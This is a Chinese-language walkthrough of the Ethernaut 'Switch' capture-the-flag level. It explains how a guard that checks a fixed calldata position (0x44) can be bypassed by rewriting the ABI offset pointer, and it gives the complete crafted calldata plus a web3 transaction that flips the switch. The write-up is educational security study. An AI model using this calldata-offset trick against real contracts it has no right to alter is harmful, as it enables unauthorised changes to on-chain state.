---
layout: default
title: Ethernaut Switch 解題紀錄
---

# Ethernaut Switch 解題紀錄

> OpenZeppelin Ethernaut · Switch · 題目連結：[Ethernaut](https://ethernaut.openzeppelin.com/)

目標合約 Switch 有一個開關 `switchOn`，初始是關的。要打開它只能呼叫 `turnSwitchOn()`，但這個函式被層層保護。破關目標是：**把 `switchOn` 變成 `true`。**

---

## 1. 題目說明

```solidity
contract Switch {
    bool public switchOn; // 開關，初始是關的
    bytes4 public offSelector = bytes4(keccak256("turnSwitchOff()"));

    modifier onlyThis() {
        require(msg.sender == address(this), "Only the contract can call this");
        _;
    }

    modifier onlyOff() {
        bytes32[1] memory selector;
        assembly {
            calldatacopy(selector, 0x44, 0x04) // 從 calldata 第 0x44 位置抓 4 bytes
        }
        require(selector[0] == offSelector, "Can only call the turnSwitchOff function");
        _;
    }

    function flipSwitch(bytes memory _data) public onlyOff {
        (bool success, ) = address(this).call(_data);
        require(success, "call failed :(");
    }

    function turnSwitchOn() public onlyThis {
        switchOn = true;
    }

    function turnSwitchOff() public onlyThis {
        switchOn = false;
    }
}
```

---

## 2. 預備知識

### calldata

calldata 是「呼叫合約時夾帶的那串資料」，內容是：前 4 bytes 的函式 selector（要呼叫哪個函式），後面接著各個參數的編碼。

### selector

函式的 4-byte 身分證，等於 `keccak256("函式簽名")` 的前 4 bytes。本關會用到三個：`flipSwitch(bytes)` = `30c13ade`、`turnSwitchOff()` = `20606e15`、`turnSwitchOn()` = `76227e12`。

### 動態型別與 offset 指標

- **固定大小型別**（如 `uint256`、`address`）直接原地放。
- **動態大小型別**（如 `bytes`、`string`、陣列）大小會變，事先不知道要留多少空間，所以 ABI 編碼把 calldata 分成兩段：前段（head）放一個 **offset 指標**，告訴程式「真正的資料在往後第幾個位置」；後段（tail）才放真正的「長度 + 內容」。

`flipSwitch(bytes _data)` 在**正常編碼**下，calldata 排法如下（每格 32 bytes）：

| 位置 | 內容 | 說明 |
|------|------|------|
| 0x00 | `flipSwitch` selector | 呼叫哪個函式 |
| 0x04 | offset = 0x20 | 指標：_data 內容在往後 0x20 處 |
| 0x24 | length | _data 的長度 |
| 0x44 | 內容 | _data 真正的資料（內層 selector） |

**重點：正常編碼時，_data 的內容剛好落在 0x44。** 這正是 `onlyOff` 守衛寫死去抓 0x44 的原因——它假設大家都用正常編碼。

---

## 3. 代碼解說

- `turnSwitchOn()` 有 `onlyThis`：只有合約自己能呼叫。用錢包直接呼叫會被擋。
- `flipSwitch(bytes _data)` 內部做 `address(this).call(_data)`：讓合約拿 `_data` 去呼叫自己。所以把 `turnSwitchOn()` 的 calldata 當 `_data` 傳進 flipSwitch，就能讓合約自己去呼叫 turnSwitchOn（滿足 onlyThis）。
- 但 `flipSwitch` 有 `onlyOff`：用組合語言從 calldata 第 0x44 位置抓 4 bytes，要求等於 `turnSwitchOff` 的 selector。等於**強迫你「看起來像是在呼叫 turnSwitchOff」**，才讓你用 flipSwitch。

---

## 4. 漏洞分析

`onlyOff` 的致命假設是：它寫死去抓 **calldata 第 0x44 位置**，以為那裡一定是 `_data` 的內容。但 `_data` 是動態型別，它在 calldata 裡的位置是由 **offset 指標**決定的，而**這個 offset 可以被手動構造的 calldata 操控**。

於是漏洞在於：**檢查的人和執行的人，讀的是 calldata 裡不同的位置。**

- **守衛 `onlyOff`**：讀**固定位置** 0x44。
- **執行者 `flipSwitch`**：讀 **offset 指標指向的位置**。

兩者讀不同地方，所以同一份 calldata 可以對兩個讀者各說一套——在 0x44 放 `turnSwitchOff` selector 騙過守衛，把真正的 `_data`（改 offset 指到別處）放成 `turnSwitchOn` selector 讓它執行。

---

## 5. 攻擊 calldata 的構造

把 offset 從正常的 `0x20` 改成 `0x60`，`_data` 的真正內容就被推到後面，0x44 就空出來放誘餌：

| 位置 | 內容（32 bytes） | 作用 |
|------|------------------|------|
| 0x00 | `30c13ade` | flipSwitch selector |
| 0x04 | `...0060` | **offset = 0x60**（把真資料推到後面） |
| 0x24 | `...0000` | 填充 |
| 0x44 | `20606e15...` | **誘餌：turnSwitchOff selector**（騙過 onlyOff） |
| 0x64 | `...0004` | 真正 _data 的長度 = 4 |
| 0x84 | `76227e12...` | **真資料：turnSwitchOn selector**（實際被執行） |

串成一條（送交易用的 data）：

```
0x30c13ade
0000000000000000000000000000000000000000000000000000000000000060
0000000000000000000000000000000000000000000000000000000000000000
20606e1500000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000004
76227e1200000000000000000000000000000000000000000000000000000000
```

> offset = 0x60 表示 _data 從「參數區開頭 0x04」往後 0x60 處開始，也就是 0x04 + 0x60 = 0x64（長度），內容在 0x64 + 0x20 = 0x84。守衛讀 0x44 看到 off、執行者跟著 offset 跳到 0x84 拿到 on，兩者脫鉤。

---

## 6. 解題思路

### 要突破的兩道驗證

要打開開關，只能呼叫 `turnSwitchOn()`，但它被兩道驗證夾住。這關的核心就是如何同時突破它們：

**驗證一 ── `onlyThis`（掛在 `turnSwitchOn` 上）**

- **要求**：`msg.sender == address(this)`，也就是只有合約自己能呼叫。
- **突破**：透過 `flipSwitch` 內部的 `address(this).call(_data)`，讓合約拿我給的 `_data` 去呼叫自己。這樣 `msg.sender` 變成合約本身，驗證自動通過。

**驗證二 ── `onlyOff`（掛在 `flipSwitch` 上）**

- **要求**：calldata 固定位置 **0x44** 的 4 bytes 必須等於 `turnSwitchOff()` 的 selector。等於強迫我「看起來像是在呼叫 turnSwitchOff」。
- **突破**：利用「守衛讀固定位置、執行者跟 offset 指標走」的落差（見下節），在 0x44 放 off selector 騙過守衛，把真正要執行的 on selector 藏到 offset 指向的別處。

**矛盾點**：驗證二要我「看起來在呼叫 off」，但我真正想執行的是 on。化解這個矛盾，正是這關的關鍵。

### 關鍵：兩個讀者讀不同位置

這個矛盾能化解，是因為 calldata 有兩段程式會去讀它，但方式不同：

- **守衛 `onlyOff`** 讀的是**固定位置 0x44**，寫死在組合語言裡，不管別的。
- **執行者 `flipSwitch`** 讀的是 `bytes _data`，而動態型別的實際位置是由 **offset 指標**決定的——它會「先看指標、再跳到指標指的地方」拿資料。

守衛犯的錯，是用「固定位置」去檢查一個「位置其實可變」的東西。正常 ABI 編碼下 _data 內容的確落在 0x44，守衛就假設它永遠在那；但只要手動把 offset 指標改大，就能讓「守衛檢查的位置」和「實際執行的內容」分家。

可以比喻成一份有「封面」和「內頁」的文件：守衛只檢查封面（固定位置 0x44），封面寫「我要關開關」就放行；但真正辦事的人翻到指標指定的頁碼（offset 指向處）去照做，那一頁寫的是「開開關」。

### 構造這份「封面騙人、內頁辦事」的 calldata

1. 在 **0x44** 放 `turnSwitchOff` 的 selector（`20606e15`）當誘餌，讓守衛讀到「off」而放行。
2. 把 offset（0x04 處）從正常的 `0x20` 改成 `0x60`，把真正的 `_data` 推到 0x64（長度）、0x84（內容）。
3. 在 0x84 放 `turnSwitchOn` 的 selector（`76227e12`），這才是 `flipSwitch` 跟著指標拿到、實際 `call` 執行的內容。

### 執行流程

```
你的錢包 → flipSwitch(手工 calldata)
  ├ onlyOff 讀 0x44 → 看到 20606e15（off）→ 放行 ✓
  └ flipSwitch 跟 offset 0x60 → 跳到 0x84 → 拿到 76227e12（on）
       ↓ address(this).call(_data)
     turnSwitchOn()
       └ onlyThis：msg.sender == address(this) ✓（合約呼叫自己）
       ↓
     switchOn = true 破關
```

因為 `flipSwitch` 只有 `onlyOff`、沒有 `onlyThis`，所以**不需要寫攻擊合約**——用錢包直接送這份手工 calldata 給題目合約即可。守衛放行後，flipSwitch 內部的自我呼叫讓 `turnSwitchOn` 的 `onlyThis` 自動成立。

---

## 7. 解題方法

1. 在 Ethernaut 的 Switch 頁面按 **Get new instance**。
2. 開主控台（F12），直接送手工構造的 calldata：

   ```javascript
   await web3.eth.sendTransaction({
       from: player,
       to: contract.address,
       gas: 100000,
       data: "0x30c13ade0000000000000000000000000000000000000000000000000000000000000060000000000000000000000000000000000000000000000000000000000000000020606e1500000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000476227e1200000000000000000000000000000000000000000000000000000000"
   })
   ```

3. 驗證：

   ```javascript
   await contract.switchOn()
   ```

   回傳 `true` 即成功，按 **Submit instance** 破關。

> **實作提醒：**
> - 手動指定 `gas: 100000`：這筆交易實際只用約 5 萬 gas，但 MetaMask 看不懂手工 calldata、估不出 gas，若不指定會套用超大上限，誤報「餘額不足」。指定小上限即可避免。
> - MetaMask 可能顯示「This transaction is likely to fail」。這是誤判——它的模擬器追不進 `flipSwitch` 內部的自我呼叫，並非真的會失敗，按確認送出即可。
> - calldata 的每一碼都不能錯。長度欄位、offset、selector 任何一個位元偏移，`onlyOff` 讀到的位置就會跑掉而 revert。
